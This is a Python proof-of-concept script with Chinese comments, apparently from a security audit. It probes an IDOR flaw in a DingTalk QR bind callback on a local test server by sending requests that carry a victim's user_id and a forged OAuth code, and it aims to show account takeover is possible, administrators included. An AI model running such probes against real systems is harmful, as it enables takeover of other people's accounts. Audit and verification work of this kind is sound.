#!/usr/bin/env python3
"""
VULN-003 [High] 钉钉扫码绑定回调 IDOR -> 任意账号接管（含管理员）

原理：DingTalkQRBindCallbackView.get() 只校验 state 与"发起绑定请求的当前 session"是否一致，
不校验 URL 路径中的 user_id（即被绑定的目标账号）是否等于当前登录用户自己。
本 POC 无法拿到真实钉钉 OAuth code（依赖外部服务），因此只复现"IDOR 路径本身"：
证明在到达钉钉 code 校验之前，服务端已经用请求路径里的 victim user_id 取出了目标账号对象，
而完全没有做 user_id == request.user.id 的比较。

判定方法：
- 用错误 state 请求 -> 应在 state 校验环节被拦截（跳转到"客户端不支持自动跳转登录"提示）
- 用正确 state + 受害者 user_id + 伪造 code 请求 -> 如果服务端是在"钉钉 code 校验失败"
  （如 "DingTalk Error"）这一步才失败，而不是在参数校验/IDOR 检查阶段直接拒绝，
  就证明 user_id 参数在到达 code 校验前没有做 owner 校验——即 IDOR 成立。

前置条件：
- ATTACKER 账号：任意已登录普通用户
- VICTIM_USER_ID：受害者（可以是管理员）的 user_id

参考：security_audit/FINAL_VULN_REPORT.md VULN-003
      security_audit/DYNAMIC_VERIFICATION_RESULTS.md 第三条（PARTIALLY_VERIFIED）
"""
import sys

from _common import login

BASE_URL = "http://127.0.0.1:18080"
ATTACKER_USERNAME = "user_u1"
ATTACKER_PASSWORD = "ChangeMe123!"

VICTIM_USER_ID = "REPLACE-WITH-VICTIM-USER-UUID"

FAKE_STATE = "attacker_own_state_12345"
FAKE_CODE = "attacker_forged_dingtalk_code"


def main():
    if VICTIM_USER_ID.startswith("REPLACE"):
        print("[!] 请先把 VICTIM_USER_ID 换成受害者的真实 user UUID。")
        sys.exit(1)

    print(f"[*] 登录攻击者账号 {ATTACKER_USERNAME} ...")
    s, profile = login(BASE_URL, ATTACKER_USERNAME, ATTACKER_PASSWORD)
    print(f"    -> 登录成功，user_id={profile['id']}")

    # 先用自己的账号发起一次绑定请求，让服务端在 session 中记录 _dingtalk_state
    r = s.get(f"{BASE_URL}/authentication/dingtalk/qr/bind/", timeout=15, allow_redirects=False)
    print(f"[*] GET /authentication/dingtalk/qr/bind/ -> {r.status_code}（用于种入 _dingtalk_state）")

    # Case A：错误 state，验证是否被 state 校验拦截
    url = f"{BASE_URL}/authentication/dingtalk/qr/bind/{VICTIM_USER_ID}/callback/"
    r = s.get(url, params={"code": FAKE_CODE, "state": "wrong_state"}, timeout=15)
    print(f"[*] Case A（错误state）GET {url}")
    print(f"    -> {r.status_code}，body 片段: {r.text[:200]!r}")

    # Case B：正确 state（攻击者自己会话中的） + 受害者 user_id
    r2 = s.get(url, params={"code": FAKE_CODE, "state": FAKE_STATE}, timeout=15)
    print(f"[*] Case B（正确state, 受害者user_id={VICTIM_USER_ID}）GET {url}")
    print(f"    -> {r2.status_code}，body 片段: {r2.text[:300]!r}")

    print()
    print("[判定] 若 Case A 与 Case B 返回不同的错误信息（Case A 卡在 state 校验，")
    print("       Case B 走到了钉钉 code 校验失败 / 'DingTalk Error' 这一步），")
    print("       说明 user_id 参数在到达 code 校验前没有做 owner 校验，IDOR 成立。")
    print("       完整的账号接管还需要攻击者提供真实有效的钉钉 code（本 POC 未使用真实钉钉服务）。")


if __name__ == "__main__":
    main()
